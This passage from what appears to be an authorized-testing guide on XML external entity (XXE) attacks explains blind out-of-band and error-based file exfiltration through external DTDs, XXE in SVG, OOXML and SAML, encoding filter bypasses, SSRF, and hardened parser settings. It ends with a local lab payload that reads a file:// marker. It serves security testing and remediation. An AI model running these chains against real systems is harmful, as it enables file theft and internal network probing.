| Ruby built-in REXML | Pure-Ruby parser with its own entity handling and its own expansion limits; test it separately from Nokogiri |

The inventory rule is unchanged: name the parser and version, never
just the language.

## Parameter-entity mechanics in depth

Parameter entities are the mechanism behind almost every blind XXE
chain, and the source of most confusion in XXE reports. This section
records how they actually work, so payload behaviour can be predicted
instead of guessed.

### Declaration, reference, and where each is legal

| Construct | Syntax shape | Where it may appear |
|---|---|---|
| Internal parameter entity declaration | `<!ENTITY % name "value">` | DTD only |
| External parameter entity declaration | `<!ENTITY % name SYSTEM "uri">` | DTD only |
| Parameter entity reference | `% name ;` | Inside the DTD, between or within declarations |
| Internal general entity declaration | `<!ENTITY name "value">` | DTD (internal or external subset) |
| External general entity declaration | `<!ENTITY name SYSTEM "uri">` | DTD |
| General entity reference | `& name ;` | Document content (and attribute values, with restrictions) |

Rules that decide whether a blind chain can work at all:

- Parameter entity references are not recognised inside declarations
  in the internal DTD subset of a standalone document in the same
  way they are in an external DTD. This single XML rule is why blind
  exfiltration normally requires the parser to load an external DTD:
  inside an external DTD, parameter entities may be used inside
  other declarations, which is what lets a payload build a new
  entity definition out of a file's contents.
- In the internal subset, a parameter entity reference may appear
  between declarations (for example to include a conditional section
  or a whole external subset), but not inside a markup declaration.
  A payload that tries to nest a parameter entity inside an entity
  declaration in the internal subset will fail on a conforming
  parser, and that failure is expected behaviour, not a defence.
- General entities cannot be referenced inside the DTD at all, and
  parameter entities cannot be referenced in document content. A
  payload that mixes the two up fails silently on many parsers.
- An entity must be declared before it is referenced in content.
  Forward references in the DTD are resolved because the whole DTD
  is processed before content, but a reference to a completely
  undeclared entity is a well-formedness or validity error depending
  on the parser and whether a DTD was expected.

### The evaluation order inside a DTD

Understanding the order explains why the classic blind chain is built
in three steps rather than one:

| Step | What the parser does | Why the payload is shaped that way |
|---|---|---|
| 1 | Reads the internal subset and notes the external parameter entity pointing at the attacker DTD | The internal subset can legally reference a parameter entity between declarations |
| 2 | Fetches and parses the external DTD | Inside an external DTD, parameter entities may be used inside declarations |
| 3 | Evaluates a parameter entity that reads the target file as an external parameter entity | The file contents become DTD text, not document content |
| 4 | Uses those contents inside a new entity declaration via a nested parameter entity reference | This is the step the internal subset forbids and the external DTD permits |
| 5 | Declares a general entity whose value contains the file contents embedded in a URL | The declaration itself is now well-formed DTD text |
| 6 | References that general entity, or declares an external entity with the constructed URL and references it | Referencing it forces the parser to request the URL |

Two failure modes follow directly from this order:

| Symptom | Mechanical cause |
|---|---|
| The attacker DTD is fetched but no second request ever arrives | The parser loaded the external DTD but does not permit parameter entities inside declarations, or it refused the file-reading parameter entity |
| A parse error occurs immediately after the DTD fetch | The file contents contained characters that are illegal in the constructed declaration (for example a `%` or `&` character, or a newline where the construction expected a single token) |
| Only the first line of a file is ever exfiltrated | The construction placed the file contents in a context where whitespace or a newline terminates the value |
| The callback URL arrives but is empty | The file was empty, unreadable (so the entity expanded to nothing), or the read happened after the URL was already constructed |
| The same payload works against one parser and not another on identical input | The parsers differ on parameter-entity handling in the external subset, which is a documented area of implementation variance |

### Conditional sections and DTD inclusion

External DTDs also support conditional sections, which appear in
some payloads and in legitimate large DTDs:

| Construct | Purpose | Relevance |
|---|---|---|
| `INCLUDE` conditional section | Includes a block of declarations | Can be toggled by a parameter entity, which is why some local-DTD techniques work |
| `IGNORE` conditional section | Skips a block of declarations | Legal only in an external DTD subset or external parameter entity, not in the internal subset |
| External DTD subset via DOCTYPE | `SYSTEM` identifier on the DOCTYPE itself | A document can point its whole external subset at an attacker URL without any parameter entity at all |

### Standalone declarations and well-formedness

| Document property | Effect on entity handling |
|---|---|
| `standalone="yes"` in the XML declaration | Asserts the document does not depend on external declarations; a conforming parser may behave differently, but many parsers do not enforce this as a security boundary |
| No XML declaration at all | Perfectly legal; filters that require a declaration at offset zero are bypassable and are not a defence |
| A DOCTYPE with only a public identifier | The parser may resolve the public identifier through a catalog; catalog resolution is another place external files can enter |

## Blind XXE via an external DTD, step by step

This section expands Phase 6 into an operational sequence. It assumes
the scope gate is complete and the callback infrastructure is the
permitted one named there.

### Preconditions to verify first

| Precondition | How to verify | If it fails |
|---|---|---|
| Parser accepts a DOCTYPE | Internal-entity probe from Phase 3 | Stop; try upload and second-order surfaces |
| Parser loads an external DTD | Host a DTD containing only a harmless marker entity and observe the fetch | Blind OOB via DTD is unavailable; fall back to error-based or in-band tests |
| Parser permits parameter entities inside declarations in an external DTD | Marker chain that builds a second entity from a known constant and calls back | Record partial evaluation; the DTD fetch alone is still a finding |
| Egress from the parser reaches the callback host | Unique-token DTD URL appears in the callback log | Try DNS-only callbacks; if those also fail, record egress as blocked |
| The target value is readable by the parser's process | Only testable with the agreed proof file | Do not substitute a different, more sensitive file |

### Sequence

1. Generate a unique token for this surface and this attempt. Put the
   token in the DTD URL path so the first callback is attributable.
2. Host the external DTD. Its first version should do nothing except
   define a constant and trigger a callback containing that constant.
   This isolates "DTD is evaluated" from "file can be read".
3. Submit the XML whose internal subset references the external
   parameter entity. Record request, timing, and response.
4. Check the callback log for the DTD fetch itself. No fetch means
   the external DTD was not loaded; a fetch with no further request
   means evaluation stopped inside the DTD.
5. Only after the constant round-trips, change the DTD so a parameter
   entity reads the single agreed proof file and the callback carries
   its first line or an agreed marker derived from it.
6. URL-encode at the DTD level where the construction allows it, and
   expect characters such as `#`, `%`, `&`, spaces, and newlines in
   file content to corrupt naive constructions. A corrupted callback
   is a payload problem, not proof the file is unreadable.
7. Stop when the agreed value arrives. Do not iterate over further
   files, and do not convert the working chain into a bulk reader.

### Distinguishing the four callback outcomes

| Callback log shows | Meaning | Classification |
|---|---|---|
| Nothing at all | External DTD not loaded, or egress blocked | No OOB proof yet; try error channel |
| Only the DTD fetch | External DTD loading is enabled | External resolution proven; exfiltration not yet proven |
| DTD fetch plus a callback with a constant | Full parameter-entity evaluation works | Blind channel proven with controlled data |
| DTD fetch plus a callback carrying the agreed file value | File was read and encoded into the request | Blind file disclosure proven |

### DNS-only variant

When HTTP egress is filtered but DNS resolution is not, the same
chain can place a short value in a subdomain label of a domain whose
authoritative DNS the tester controls.

| Constraint | Consequence |
|---|---|
| DNS labels are at most 63 characters and case-insensitive | Values must be short, lower-cased or encoded in a case-safe alphabet such as hexadecimal or base32 |
| Many characters legal in file content are illegal in a DNS name | Encode before embedding; raw file text will not survive |
| Resolvers may cache and may retry | Expect duplicate queries and do not treat a duplicate as a second exfiltration |
| Only the first short fragment is practical | Proof with an agreed marker only; DNS is the lowest-bandwidth channel |

## Error-based exfiltration in depth

Error-based extraction uses the parser's own error messages as the
output channel. It is slower and more fragile than OOB, but it works
where egress is fully blocked and errors are returned or logged in a
place the tester can observe (including a log view, an admin panel,
or an error-tracking integration in scope).

### How the channel is constructed

The principle: build a URI or an entity name out of the target value,
then force the parser to attempt to use it in a way that must fail.
The parser's error message quotes the failing URI or name, and with
it the value.

| Variant | Construction idea | Where the value surfaces |
|---|---|---|
| Nonexistent-file error | The value becomes part of a file path that does not exist | "Failed to load" / "no such file" error naming the path |
| Invalid-URI error | The value becomes part of a URL the parser rejects or cannot resolve | Error naming the full constructed URL |
| Undefined-entity error | The value becomes part of an entity name that is then referenced but not declared | Error naming the entity |
| External-DTD error chain | An external DTD defines the value-bearing entity and then deliberately triggers an error | Error returned when the main document is parsed, carrying the DTD-evaluated value |
| Encoding error | The value is placed where a character encoding error must be reported | Error quoting the offending bytes, on some parsers only |

### Practical limits, stated honestly

| Limit | Why it exists |
|---|---|
| Usually one short line per request | Newlines and spaces terminate or corrupt the constructed name or URI |
| Many characters break the construction | `%`, `&`, `<`, `#`, and quotes have syntactic meaning in DTDs and URIs |
| Production error handling often hides parser errors | A generic 500 with no parser text closes the channel even though the parser is vulnerable |
| Some parsers truncate error messages | Long values are cut; only a prefix is recoverable |
| The channel is extremely noisy in logs | Every attempt is a visible parse failure; agree this with the scope owner in advance |

Error-based proof therefore follows the same rule as OOB proof: one
short agreed value, captured once, is the finding. Scripting the
channel to walk a whole file character by character converts a
proof-of-concept into bulk extraction and is outside this skill.

### Error differentials without exfiltration

Even where no value can be folded into an error, differences between
errors are a detection signal:

| Pair of requests | Differential that matters |
|---|---|
| Entity pointing at an existing file vs a nonexistent file | Different error text or timing suggests the parser attempted the read |
| Entity pointing at a reachable internal host vs an unreachable one | Error or timing difference suggests SSRF reachability |
| Valid external DTD vs malformed external DTD | A changed error proves the DTD was fetched and parsed |
| DOCTYPE present vs absent, all else equal | Any behavioural difference proves DTD processing is active |

Record differentials as detection evidence only. A timing difference
is a hint that justifies an OOB attempt; it is not by itself proof of
file disclosure.

## XXE inside file formats

File formats that embed XML are where most testers under-test. Each
format below has a specific XML part, a specific moment when it is
parsed, and a specific library that usually does the parsing.

### Office Open XML (DOCX, XLSX, PPTX)

OOXML files are ZIP archives of XML parts plus relationships files.

| Part | Format | Why it matters |
|---|---|---|
| `word/document.xml` | DOCX | Main document body; parsed on import, preview, and conversion |
| `word/_rels/document.xml.rels` | DOCX | Relationship targets can include external references |
| `xl/workbook.xml`, `xl/worksheets/sheetN.xml` | XLSX | Workbook and sheet data; parsed by spreadsheet importers |
| `xl/sharedStrings.xml` | XLSX | Shared string table; a large, commonly parsed part |
| `ppt/slides/slideN.xml` | PPTX | Slide content |
| `docProps/core.xml`, `docProps/app.xml` | All | Metadata parts, sometimes parsed by a different, lighter parser than the body |
| `[Content_Types].xml` | All | Parsed very early, often before any validation of the rest |

Testing notes:

- Change one part at a time and keep the ZIP structure, content types,
  and relationships valid, so a rejection is attributable to the XML
  payload and not to a corrupt archive.
- A DOCTYPE is not part of normal OOXML. Many office libraries strip
  or reject it, while many server-side import libraries (document
  converters, text extractors, thumbnailers) hand the part to a
  general XML parser that does not. The server-side importer, not the
  desktop office suite, is the target.
- Check conversion and preview features specifically: "download as
  PDF", "view online", and full-text indexing all re-parse the parts,
  often with a different library from the upload handler.
- Libraries historically involved in OOXML parsing include Apache POI
  on Java stacks and various `docx` / spreadsheet packages elsewhere;
  name the library in the finding when it can be identified.

### SVG

SVG is XML, is routinely uploaded as an "image", and is parsed by
image pipelines that would never be described as XML endpoints.

| Processing moment | Typical parser class | XXE relevance |
|---|---|---|
| Avatar / image upload validation | Image library or XML parser used to sniff the file | A DOCTYPE with an external entity may be evaluated during validation itself |
| Thumbnail generation | Rasteriser (for example librsvg, Batik, ImageMagick delegates, browser-based renderers) | Rasterisers differ widely in DTD handling; several disable external entities, others historically did not |
| Inline display in a page | The viewer's browser | Modern browsers do not resolve external entities in SVG loaded as an image; SVG inlined into HTML is a different, script-related risk |
| Icon / asset pipeline in a build | Node or Java tooling | Build-time parsing moves the impact to the build server |

SVG testing notes:

- Test both an external entity in the SVG body and an external DTD
  referenced from the SVG's DOCTYPE; the two are handled differently
  by different rasterisers.
- Also test non-XXE SVG risks separately (script, external references
  in `image` / `use` elements) and do not conflate them with XXE in
  the report.
- A service that converts SVG to PNG on a server is a classic blind
  XXE surface: nothing about the returned PNG shows the entity, so
  the callback log is the only detector.

### SOAP, XML-RPC, and web-service envelopes

| Surface | XXE-relevant property |
|---|---|
| SOAP 1.1 / 1.2 envelopes | The envelope is XML parsed before authentication on many stacks; a DTD in the envelope is outside the SOAP specification's expectations but many parsers process it before any schema check |
| SOAP with Attachments / MTOM | The root envelope is still XML; attachment parts are usually not XML-parsed |
| XML-RPC | A small XML vocabulary parsed by a general parser; entity handling is entirely the underlying parser's |
| WS-Security / SAML-bearing SOAP | The security header is XML inside XML; signature validation introduces a second parse (see below) |
| `text/xml` vs `application/soap+xml` | Content type changes which framework handler runs, and therefore which parser configuration applies |

### SAML assertions

SAML deserves separate treatment because the parser runs before
authentication by design: the identity provider or service provider
must parse the assertion to decide who is logging in.

| Property | Consequence for testing |
|---|---|
| Parsing is pre-authentication | An XXE proof here is an unauthenticated finding; state that explicitly |
| Signature validation parses the XML again | The parser used for signature checking may differ from the parser used for the initial read; test the response flow as a whole |
| Many SAML libraries hardened their parsers after public XXE disclosures | A patched library on one service does not imply the home-grown SAML handler next to it is patched |
| Assertions are often base64-encoded and form-posted | The XML surface is hidden inside an encoded form field; inventory must include SSO endpoints |

### RSS, Atom, and feed import

| Property | Consequence |
|---|---|
| The application fetches a URL the user supplies | SSRF exists by design; XXE adds file disclosure and internal DTD tricks on top of it |
| Parsing is usually asynchronous and scheduled | Callback detection must cover the refresh interval, not just the submission response |
| Feed parsers are often old, permissive libraries chosen for tolerance of broken feeds | Tolerance of broken markup correlates with DTD processing staying enabled |
| OPML import | An uploaded OPML file is XML and is frequently parsed by the same feed library |

### GPX, KML, and geospatial formats

| Format | Structure | Note |
|---|---|---|
| GPX | A single XML document of tracks, routes, and waypoints | Fitness and mapping imports parse it server-side for route rendering; a DOCTYPE is never legitimate in GPX |
| KML | A single XML document, sometimes zipped as KMZ | Google Earth vocabulary; server-side parsers vary from hardened to general-purpose |
| GeoRSS | RSS with geographic elements | Inherits every RSS consideration above |

### Other XML-bearing formats to inventory

| Format | Embedded XML |
|---|---|
| EPUB | `content.opf` package document and XHTML content files, inside a ZIP |
| ODF (ODT, ODS, ODP) | `content.xml`, `styles.xml`, `META-INF/manifest.xml` inside a ZIP |
| XPS | FixedDocument and related parts inside a ZIP |
| BPMN / DMN | XML process definitions parsed by workflow engines on import |
| Android manifests and resources in APK analysis pipelines | XML parsed by whatever tooling ingests the upload |
| Configuration and backup imports (network devices, CI, monitoring) | Vendor XML parsed by an import wizard, frequently with a legacy parser |
| `plist` files | XML property lists parsed by Apple-ecosystem tooling |

## Encoding-based filter bypass

Filters that inspect an XML body as text can disagree with the parser
about what the body says. Encoding is the main source of disagreement.
This section describes the mechanism for detection and for explaining
findings; it is not a licence to evade a control on a system outside
scope.

### How XML encoding detection works

An XML parser determines a document's encoding from, in order of
precedence in practice: transport information, a byte-order mark
(BOM), the first bytes of the XML declaration (whose pattern reveals
the encoding family), and the `encoding` attribute of the declaration
itself. A text filter usually assumes UTF-8 or the platform default.

| Encoding | What a naive filter sees | What the parser does |
|---|---|---|
| UTF-16LE with BOM | The ASCII keywords (`DOCTYPE`, `SYSTEM`) appear interleaved with NUL bytes, so plain substring matching fails | The BOM tells the parser the encoding; the document is decoded and the DTD is processed normally |
| UTF-16BE with BOM | Same NUL-interleaving, byte order reversed | Same normal processing after decoding |
| UTF-7 (historical) | Keywords are encoded in a shifted form | Modern parsers largely reject UTF-7; relevant only to very old stacks, and claims about it should be verified per parser |
| EBCDIC code pages (for example IBM037) | Bytes bear no resemblance to ASCII keywords | A parser that honours the declared encoding decodes the document correctly; mainframe-adjacent and Java parsers are the realistic cases |
| UTF-8 with BOM | A three-byte prefix before `<?xml` | Legal; defeats filters that require the document to start exactly with `<?xml` |
| No declaration, transport-declared charset | Nothing in the body names an encoding | The parser follows the transport / API contract; a filter inspecting only the body cannot know which decoding will be applied |

### Other filter / parser disagreements (not encoding)

| Disagreement | Mechanism |
|---|---|
| Case and whitespace inside declarations | XML keywords are case-sensitive, so this is limited; but whitespace and line breaks inside a DOCTYPE are flexible, and filters written as single regular expressions often miss legal layouts |
| Parameter entity used to assemble a keyword | A filter looking for a literal `SYSTEM` string can miss a document in which the relevant declaration is built inside an external DTD the filter never fetches |
| Content-type confusion | The filter inspects only `application/xml` bodies while the application also parses XML sent as `text/plain`, form data, or inside JSON string fields |
| Second-order parsing | The filter inspects the upload, but the vulnerable parse happens later in a converter or indexer that the filter does not cover |
| Compression | A gzipped or zipped body is opaque to a body filter and transparent to the application that decompresses then parses |

Report these correctly: the finding is always the enabled external
entity resolution. A bypass is only the delivery detail that explains
why an existing filter did not stop it, and the remediation is to fix
the parser configuration, not to write a better keyword filter.

## Denial-of-service entity-expansion classes

This skill does not send expansion payloads (see Authorization &
scope). The classes below are recorded so an operator can recognise
them in code review, in logs, and in vendor documentation, and can
report a missing expansion limit without ever demonstrating it live.

| Class | Mechanism | Observable signature |
|---|---|---|
| Exponential entity expansion ("billion laughs") | Nested internal entities, each defined in terms of several copies of the previous one, so a small document expands to a vastly larger in-memory string | Tiny input, extreme memory growth during parsing, parser killed or out-of-memory error |
| Quadratic expansion | One very large entity (or a large number of moderate entities) referenced many times, so expansion grows with the product of definition size and reference count | Large but not exponential slowdown; harder to distinguish from a merely big document |
| External entity expansion | Expansion driven by repeatedly referencing an external entity, adding fetch cost to expansion cost | Repeated identical outbound requests during a single parse |
| Parameter-entity expansion in DTDs | Expansion happens inside the DTD itself, before any content is produced | Resource use during the DTD phase; content-level limits may not apply |
| Deeply nested elements / attributes | Not entity expansion at all, but the same resource-exhaustion family via parser recursion or tree size | Stack or depth errors; mitigated by depth limits rather than entity limits |
| Decompression plus expansion | A compressed container (ZIP / gzip) whose XML parts also expand entities, multiplying the ratios | Small upload, very large memory footprint across two stages |

Defensive limits that correspond to these classes:

| Limit | Defends against | Where it exists |
|---|---|---|
| Maximum entity expansions | Exponential and quadratic expansion counts | JAXP `jdk.xml.entityExpansionLimit`; libxml2 internal limits; REXML expansion limits |
| Maximum total expanded entity size | Large-result expansion regardless of count | JAXP `jdk.xml.totalEntitySizeLimit` |
| Maximum characters from entities per document | Slow, distributed expansion | .NET `XmlReaderSettings.MaxCharactersFromEntities` |
| Maximum document size and element depth | Non-entity resource exhaustion | Application upload limits; parser `huge_tree`-style flags kept off in lxml / libxml2 |
| DTD prohibition | All of the above at once | Every stack's "disallow DOCTYPE" setting; the only complete answer |

If a review shows no limit and no DTD prohibition, report it as a
configuration observation with the class it permits. Do not prove it
on a shared or production service.

## SSRF via XXE, in depth

Every external entity is a server-side request. This section separates
what an XXE-SSRF proof may show from what it may not be stretched into.

### What the parser will and will not fetch

| Factor | Practical behaviour |
|---|---|
| Schemes | `http` and `https` are the common network schemes; `file` is the common local scheme. Others (`ftp`, `jar`, `netdoc`, `mailto`, `php` wrappers in PHP) are parser-, runtime-, and OS-specific and must be verified per stack, never assumed |
| Redirects | Many parsers do not follow HTTP redirects for entity fetches; a redirect response may end the fetch or be treated as content. Record the actual behaviour instead of assuming browser behaviour |
| TLS verification | Parser HTTP clients vary; some verify certificates through the runtime's store, others are configured loosely inside libraries. A failed TLS fetch is not proof a host is unreachable |
| Proxies | The parser inherits the runtime's proxy configuration, which may differ from the web tier's. An entity fetch may egress through a corporate proxy the application itself does not use |
| Timeouts | Parser fetch timeouts are often long or unset compared with web request timeouts; a slow internal host can hold a parse open. Keep proof requests to fast, agreed marker hosts |
| Response handling | The fetched body is treated as XML / DTD text or as entity content. A binary or HTML response usually produces a parse error, which is itself a reachability signal |
| DNS | The parser resolves names with the server's resolver, including internal names and search domains invisible to the tester. A DNS callback proves resolution, not necessarily HTTP reachability |

### Reachability proof ladder

Climb only as high as the scope names, and stop at the first rung
that proves the point:

| Rung | Proof | What it establishes |
|---|---|---|
| 1 | Callback to the tester's external host with a unique token | The parser makes outbound requests |
| 2 | Callback to an agreed internal marker host | The parser reaches that internal segment |
| 3 | Error or timing differential for one named internal host and port | That single service appears reachable / unreachable |
| 4 | Content from one named internal URL returned in-band or via OOB | That single endpoint's response was readable as entity content |

Rungs beyond this — sweeping ports, fetching cloud instance metadata,
or requesting administrative endpoints — are a separate SSRF
engagement with its own authorization. The existence of an XXE finding
does not carry that authorization with it.

### Cloud metadata, stated plainly

Cloud instance metadata endpoints are link-local HTTP services, which
makes them reachable in principle by any SSRF, including XXE. They are
also credential-adjacent. Under this skill: do not request a metadata
endpoint unless the scope names it explicitly, and if a payload
unexpectedly returns metadata content, apply the sensitive-material
rule from Authorization & scope — stop, preserve, report.

## Per-language secure-parser configuration tables

These tables are the remediation core of a report. Each row is a
documented setting; cite the row that applies to the target's stack.

### Java

| Goal | Setting |
|---|---|
| Reject DTDs entirely (preferred) | `factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)` on the relevant factory |
| If DTDs are required: block external general entities | `factory.setFeature("http://xml.org/sax/features/external-general-entities", false)` |
| If DTDs are required: block external parameter entities | `factory.setFeature("http://xml.org/sax/features/external-parameter-entities", false)` |
| If DTDs are required: block external DTD loading | `factory.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false)` |
| Disable XInclude | `factory.setXIncludeAware(false)` (the default state; ensure no code enables it) |
| Limit expansion as a backstop | Keep `FEATURE_SECURE_PROCESSING` enabled and set JAXP limits where the deployment allows |
| Handle unsupported features correctly | A `ParserConfigurationException` / `SAXNotRecognizedException` when setting a feature must fail closed, not be caught and ignored while parsing continues |

Note: the exact factory differs per API (`DocumentBuilderFactory`,
`SAXParserFactory`, `XMLReader`, `TransformerFactory`,
`SchemaFactory`, SAXTransformerFactory). A fix applied to one factory
in a codebase that uses three is a partial fix; retest must enumerate
the factories actually in use.

### .NET

| Goal | Setting |
|---|---|
| Reject DTDs entirely (preferred, and the `XmlReader` default) | `new XmlReaderSettings { DtdProcessing = DtdProcessing.Prohibit }` |
| Parse a DTD without resolving anything external | `DtdProcessing.Parse` with `XmlResolver = null` |
| Bound entity expansion | `XmlReaderSettings.MaxCharactersFromEntities` set to a deliberate small value |
| Fix a legacy `XmlDocument` | Set `XmlDocument.XmlResolver = null` explicitly; do not rely on a framework-version default |
| Fix legacy `XmlTextReader` | Migrate to `XmlReader.Create`; if impossible, set `ProhibitDtd` and clear the resolver |

### PHP

| Goal | Setting |
|---|---|
| Rely on the modern default | On PHP 8.0+, libxml external entity loading is disabled by default; verify no code re-enables expansion |
| On PHP before 8.0 | Call `libxml_disable_entity_loader(true)` before any parse of untrusted input |
| Block network during a parse | Pass `LIBXML_NONET` in the load flags |
| Never request expansion of untrusted input | Do not pass `LIBXML_NOENT` or `LIBXML_DTDLOAD` to loaders handling untrusted documents |
| Keep the error channel visible to defenders | Use `libxml_use_internal_errors(true)` and log `libxml_get_errors()` output server-side |

### Python

| Goal | Setting |
|---|---|
| Preferred for untrusted XML | Use `defusedxml` modules in place of the corresponding standard-library or lxml entry points |
| Standard library | `xml.etree.ElementTree` does not fetch external entities, but still prefer `defusedxml.ElementTree` so DTD and expansion constructs are rejected explicitly |
| lxml hardening | `etree.XMLParser(resolve_entities=False, load_dtd=False, no_network=True, dtd_validation=False, huge_tree=False)` |
| Reject DOCTYPE outright with lxml | Combine the parser above with an application check, or use `defusedxml.lxml`, which forbids these constructs |
| XML-RPC and other stdlib surfaces | Route through the matching `defusedxml` module where one exists |

### libxml2 (C / C++, and wrappers generally)

| Goal | Setting |
|---|---|
| Do not substitute entities | Omit `XML_PARSE_NOENT` from parse options |
| Do not load an external DTD | Omit `XML_PARSE_DTDLOAD` / `XML_PARSE_DTDVALID` |
| Block network access | Include `XML_PARSE_NONET` |
| Keep protective limits | Do not pass `XML_PARSE_HUGE` for untrusted input |
| Newer libxml2 | Where available, use the library's explicit XXE-disabling parse option and confirm the deployed library version actually provides it |

### Configuration review checklist

| Question | A "yes" means |
|---|---|
| Is DOCTYPE rejected on every parse path, including uploads and imports? | The whole XXE class is closed on those paths |
| Is any resolver (`XmlResolver`, entity resolver, catalog, custom loader) set on untrusted parses? | External fetches are possible by design; justify or remove |
| Does any code pass an "expand entities" flag (`NOENT`, `LIBXML_NOENT`, `resolve_entities=True` combined with external access)? | Expansion of attacker entities is explicitly enabled |
| Are parse errors logged with the failing URI? | Defenders can see error-based probing; also confirm those errors are not reflected to unauthenticated users |
| Do all XML parts of uploaded containers go through the same hardened parser? | Container-based XXE is covered, not just the raw XML endpoint |
| Is the parser library version recorded and maintained? | Parser-level XXE fixes actually reach the deployment |

## Detection notes

Detection serves two audiences: the tester confirming a signal, and
the defender reading the report afterwards.

### Signals available to the tester

| Signal | Strength | Caveat |
|---|---|---|
| Agreed marker string in a response | Conclusive for in-band resolution | Ensure the marker could only come from the entity fetch |
| Unique-token callback hit (HTTP) | Conclusive for outbound resolution | A hit proves a request, not file readability |
| Unique-token DNS query | Conclusive for resolution attempt | Resolver caching can hide or duplicate queries |
| Parser error quoting the constructed URI or value | Conclusive for the error channel | Requires errors to be observable |
| Error differential between existing and nonexistent targets | Suggestive | Needs a stable baseline and repeated confirmation |
| Timing differential | Weak on its own | Network variance produces false positives; corroborate before reporting |

### Signals available to defenders (for the report's detection section)

| Log / telemetry source | What XXE activity looks like |
|---|---|
| Application request logs | Requests with `DOCTYPE` in the body to endpoints whose format never uses one; XML content types on endpoints documented as JSON |
| Parser / application error logs | Repeated "failed to load external entity", unknown-entity, or DTD-related parse errors from one source |
| Egress proxy / firewall logs | Server-initiated requests to unusual external hosts immediately following an XML request, especially requests for `.dtd` files |
| DNS logs | Server resolving long, high-entropy, or token-like subdomains it has no business reason to query |
| File-access monitoring | The application process opening files named in test payloads or outside its normal working set during a parse |
| Upload pipeline logs | OOXML / SVG / EPUB uploads followed by outbound requests from converter or thumbnail workers |

State detection limits honestly in the report: a service that does
not log parser errors and does not monitor egress will not see blind
XXE at all, and "no alerts fired" is not evidence that no probing
occurred.

## Worked walkthroughs

The three walkthroughs below use only agreed markers and proof files.
Names, hosts, and tokens are placeholders; in a real engagement every
one of them comes from the recorded scope gate.

### Walkthrough 1: In-band file disclosure on an XML import endpoint

Situation: an authenticated "import configuration" endpoint accepts
`application/xml` and echoes the imported values on a result page.

| Step | Action | Observation |
|---|---|---|
| 1 | Record the scope gate: endpoint, permitted callback host, one agreed proof file planted by the owner, stop conditions | Gate complete before any payload |
| 2 | Import a well-formed XML file with no DTD | Normal success page; baseline saved |
| 3 | Import a file with an internal entity in a field shown on the result page | The entity value appears expanded on the page: DTD processing is on |
| 4 | Import a file whose external entity points at the callback host's marker URL | The marker string appears on the result page and the callback log shows the fetch: external general entities resolve, in-band |
| 5 | Import a file whose external entity points at the agreed proof file | The proof file's known content appears on the result page |
| 6 | Stop. Write Evidence -> Finding -> Path: in-band file disclosure via external general entity, naming the endpoint and the parser behaviour proven | No further files are requested |

Retest expectation: after the fix, step 3's document is rejected or
the entity is left unexpanded, and steps 4 and 5 produce no callback
and no content.

### Walkthrough 2: Blind OOB exfiltration through an SVG converter

Situation: a web application accepts SVG avatars and returns a PNG.
Nothing about the response reflects the SVG's content.

| Step | Action | Observation |
|---|---|---|
| 1 | Record the scope gate, including the asynchronous conversion worker as part of the surface | Gate names both the upload endpoint and the worker |
| 2 | Upload a plain valid SVG | A PNG is returned; baseline timing noted |
| 3 | Upload an SVG whose DOCTYPE references an external DTD on the permitted callback host, with a unique token | Callback log shows a DTD fetch from the converter's egress address, seconds after upload: external DTD loading is enabled in the rasterising path |
| 4 | Replace the DTD with the constant round-trip version | Callback arrives carrying the constant: parameter-entity evaluation inside the external DTD works |
| 5 | Replace the constant with the first line of the agreed proof file, encoded for URL transport | Callback URL contains the agreed value: blind file disclosure is proven |
| 6 | Stop, remove the hosted DTD at the end of the window, and report blind OOB exfiltration, naming the converter surface specifically | The main web tier never parsed the SVG; the finding belongs to the worker's parser |

Common misread avoided here: concluding "not vulnerable" after step 2
or after an immediate-response check at step 3. The fetch came from a
different process, later, and only the callback log connected it to
the upload.

### Walkthrough 3: Error-based proof where egress is blocked

Situation: a SOAP service returns detailed parser errors, but the
environment has no outbound internet access, so no callback is
possible and none is attempted outside the scope.

| Step | Action | Observation |
|---|---|---|
| 1 | Record the scope gate; note explicitly that OOB is unavailable and the error channel is the agreed proof method | Limitation recorded, not worked around |
| 2 | Send a well-formed SOAP envelope with no DTD, then a malformed one | Baseline success and baseline error formats captured; the error includes parser text and a URI |
| 3 | Send an envelope with an internal entity | Behaviour changes, showing DTD processing is active |
| 4 | Send an external-DTD variant whose DTD builds a failing URI from the agreed proof value and then triggers an error | The returned parser error quotes the constructed URI, which contains the agreed value |
| 5 | Repeat once with a second agreed value to confirm the channel is data-driven, not coincidence | Second value also appears in the error |
| 6 | Stop and report error-based blind disclosure, with both error excerpts as evidence and the no-egress limitation stated | No bulk extraction is attempted |

Retest expectation: after the fix, the DTD-bearing envelopes are
rejected before any external DTD is evaluated, and no constructed URI
appears in any error.

### Walkthrough comparison

| Property | Walkthrough 1 | Walkthrough 2 | Walkthrough 3 |
|---|---|---|---|
| Surface | XML import endpoint | SVG upload + converter worker | SOAP service |
| Channel | In-band response | HTTP out-of-band | Parser error message |
| Entity family | External general entity | External parameter entities + external DTD | External parameter entities + external DTD |
| Proof artefact | Proof file content on a page | Agreed value in a callback URL | Agreed value inside an error |
| Main trap | Reading past the proof file | Quitting before the async parse | Trying to add an unauthorised callback when egress is blocked |

## Worked walkthrough

End-to-end proof on a tester-owned lab parser: a deliberately
vulnerable configuration resolves an external entity pointing at
an agreed marker file, then the hardened configuration rejects
the same document. Both halves run locally; the marker is the
only file read.

> [!CAUTION]
> **Authorization gate.** The payload below points at a marker
> file you create. Against any real target, the proof file, the
> callback host, and the stop condition come from the scope
> record first — never a system file as the first probe.

### Step 1 — Create the marker and the payload

```bash
mkdir -p xxe-lab && cd xxe-lab
printf 'LAB-XXE-MARKER-7f2c\n' > marker.txt
cat > payload.xml <<EOF
<?xml version="1.0"?>
<!DOCTYPE note [
  <!ENTITY xxe SYSTEM "file://$PWD/marker.txt">
]>
<note><text>&xxe;</text></note>
EOF
cat payload.xml
```

### Step 2 — Vulnerable vs hardened parser, same document

Save as `xxe_lab.py`. It parses the payload twice: once with
entity resolution enabled (the vulnerable shape), once with the
hardened settings the OWASP cheat sheet prescribes. Requires
`lxml`; the flags map to libxml2 parser options.

```python
import sys

from lxml import etree

def parse(path, hardened):
    parser = etree.XMLParser(
        resolve_entities=not hardened,   # expand entities or not
        no_network=hardened,             # block network access
        load_dtd=False,                  # never load external DTD
        dtd_validation=False,
        huge_tree=False,
    )
    tree = etree.parse(path, parser)
    return "".join(tree.getroot().itertext()).strip()

def main(path):
    vulnerable = parse(path, hardened=False)
    print(f"vulnerable parser output: {vulnerable!r}")
    hardened = parse(path, hardened=True)
    print(f"hardened parser output:   {hardened!r}")
